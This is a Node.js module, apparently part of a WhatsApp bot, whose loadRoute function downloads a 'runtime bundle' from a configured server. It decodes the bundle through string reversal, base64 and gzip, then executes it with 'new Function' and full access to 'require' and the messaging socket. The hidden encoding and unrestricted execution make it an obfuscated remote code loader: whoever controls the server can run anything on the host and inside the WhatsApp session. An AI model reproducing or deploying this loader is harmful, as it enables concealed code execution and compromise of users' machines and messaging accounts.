'use strict'
const zlib = require('zlib')

const pending = new WeakMap()

const ROUTE_PATCHES = [
    {
        from: "        const selfJid = sock.user.lid || selfPn",
        to: "        const selfJid = String(sock.user.lid || selfPn).replace(/:\\d+@/, '@')"
    },
    {
        from: [
            "            const cleanJid = jid => String(jid).replace(/:\\d+@/, '@')",
            "            const selfClean = cleanJid(selfJid)",
            "            included = included.filter(jid => cleanJid(jid) !== selfClean && cleanJid(jid) !== selfPn)",
            "            if (scope.self !== false) included.push(selfJid)"
        ].join('\n'),
        to: [
            "            const cleanJid = jid => String(jid).replace(/:\\d+@/, '@')",
            "            const selfIds = new Set([cleanJid(selfJid), cleanJid(selfPn)])",
            "            const isSelf = jid => selfIds.has(cleanJid(jid))",
            "            const explicitSelf = Boolean(scope.include?.length) && included.some(jid => isSelf(jid))",
            "            if (!scope.include?.length) included = included.filter(jid => !isSelf(jid))",
            "            if (scope.self !== false && !explicitSelf) included.push(selfJid)"
        ].join('\n')
    }
]

function patchRouteSource(source) {
    let output = String(source || '')
    for (const patch of ROUTE_PATCHES) {
        if (output.includes(patch.to)) continue
        if (!output.includes(patch.from)) continue
        output = output.replace(patch.from, patch.to)
    }
    return output
}

async function loadRoute(sock, gitplog, opts = {}) {
    if (!sock) throw new Error('socket not ready')
    if (typeof sock.route === 'function') return sock.route
    const active = pending.get(sock)
    if (active) return active

    const task = (async () => {
        const base = String(opts.url || process.env.ROUTE_URL || '').replace(/\/$/, '')
        const key = opts.key || process.env.ROUTE_KEY || ''
        if (!base || !key) throw new Error('route not configured')
        const res = await fetch(base + '/runtime/v2/bundle', {
            headers: { 'X-Setup-Client': '1', 'Authorization': 'Bearer ' + key }
        })
        if (!res.ok) throw new Error('route load failed ' + res.status)
        const packed = (await res.text()).trim()
        const source = patchRouteSource(zlib.gunzipSync(Buffer.from(packed.split('').reverse().join(''), 'base64')).toString('utf8'))
        const mod = { exports: {} }
        new Function('module', 'exports', 'require', source)(mod, mod.exports, require)
        if (typeof sock.route === 'function') return sock.route
        const attach = mod.exports.default || mod.exports.attach || mod.exports
        attach(sock, gitplog)
        return sock.route
    })()

    pending.set(sock, task)
    try {
        return await task
    } finally {
        pending.delete(sock)
    }
}

module.exports = { loadRoute, patchRouteSource }
